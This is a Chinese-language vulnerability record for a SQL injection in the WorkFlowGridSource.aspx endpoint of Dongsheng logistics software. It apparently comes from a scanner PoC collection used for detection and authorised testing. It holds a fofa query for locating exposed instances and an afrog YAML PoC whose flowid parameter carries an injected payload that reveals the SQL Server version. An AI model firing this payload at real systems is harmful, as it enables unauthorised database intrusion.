---
title: 'dongshengwuliu-workflowgridsource-sqli: 东胜物流软件WorkFlowGridSource.aspx接口存在SQL注入漏洞'
cve: ''
severity: 高危
type: ''
vendor: 东胜
product: 东胜物流管理软件
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/dongshengwuliu-workflowgridsource-sqli.yaml
biupoc_url: https://poc.biu.life/ti/hc8nxXG2qHAyc9Hb9xAJdf_xBYXXfnuOhPTbsetzN6KjVboHb4_16wTyiCcZWwUu7ecaxj3zwSxVFoK96oi3AAURMLha060SJZxKl01Jp1UWb5tpUV-syHuIhE3YjIBNVEDB-k9HLciVvwh8gzAIf9UR7dxvxCeownI2V5lUmkZhLg
references:
- https://mrxn.net/jswz/dongsheng-WorkFlowGridSource-sqli.html
- https://www.wlaqsys.com/archives/12151
- https://github.com/kk12-30/2025hvv
- https://mrxn.net/jswz/page/16
- https://zhuanlan.zhihu.com/p/1932214870562047555
---

# dongshengwuliu-workflowgridsource-sqli: 东胜物流软件WorkFlowGridSource.aspx接口存在SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/hc8nxXG2qHAyc9Hb9xAJdf_xBYXXfnuOhPTbsetzN6KjVboHb4_16wTyiCcZWwUu7ecaxj3zwSxVFoK96oi3AAURMLha060SJZxKl01Jp1UWb5tpUV-syHuIhE3YjIBNVEDB-k9HLciVvwh8gzAIf9UR7dxvxCeownI2V5lUmkZhLg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：东胜物流管理软件
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

东胜物流软件是青岛东胜伟业软件有限公司一款集订单管理、仓库管理、运输管理等多种功能于一体的物流管理软件。 东胜物流软件WorkFlowGridSource.aspx接口存在SQL注⼊漏洞fofa: body="FeeCodes/CompanysAdapter.aspx" || body="dhtmlxcombo_whp.js" || body="dongshengsoft" || body="theme/dhtmlxcombo.css"

## PoC

```yaml
id: dongshengwuliu-workflowgridsource-sqli

info:
  name: 东胜物流软件WorkFlowGridSource.aspx接口存在SQL注入漏洞
  author: avic123
  severity: high
  verified: true
  description: |
    东胜物流软件是青岛东胜伟业软件有限公司一款集订单管理、仓库管理、运输管理等多种功能于一体的物流管理软件。 东胜物流软件WorkFlowGridSource.aspx接口存在SQL注⼊漏洞
    fofa: body="FeeCodes/CompanysAdapter.aspx" || body="dhtmlxcombo_whp.js" || body="dongshengsoft" || body="theme/dhtmlxcombo.css"
  reference:
    - https://mp.weixin.qq.com/s/PH8YpZZt0VhQQUOGgIkmyA
  tags: dongshengwuliu,sqli
  created: 2025/08/22

rules:
  r0:
    request:
      method: GET
      path: /WorkFlow/WorkFlowGridSource.aspx?handle=steplist&flowid='-1/@@version--
    expression: response.status == 500 && response.body.bcontains(b"Microsoft SQL Server") && response.body.bcontains(b"SqlException:")

expression: r0()
```

独立文件：[`pocs/2025/2025_dongshengwuliu-workflowgridsource-sqli-东胜物流软件workflowgridsource-aspx接口存在sql注入漏洞.yaml`](../../pocs/2025/2025_dongshengwuliu-workflowgridsource-sqli-东胜物流软件workflowgridsource-aspx接口存在sql注入漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/dongshengwuliu-workflowgridsource-sqli.yaml
- https://mrxn.net/jswz/dongsheng-WorkFlowGridSource-sqli.html
- https://www.wlaqsys.com/archives/12151
- https://github.com/kk12-30/2025hvv
- https://mrxn.net/jswz/page/16
- https://zhuanlan.zhihu.com/p/1932214870562047555
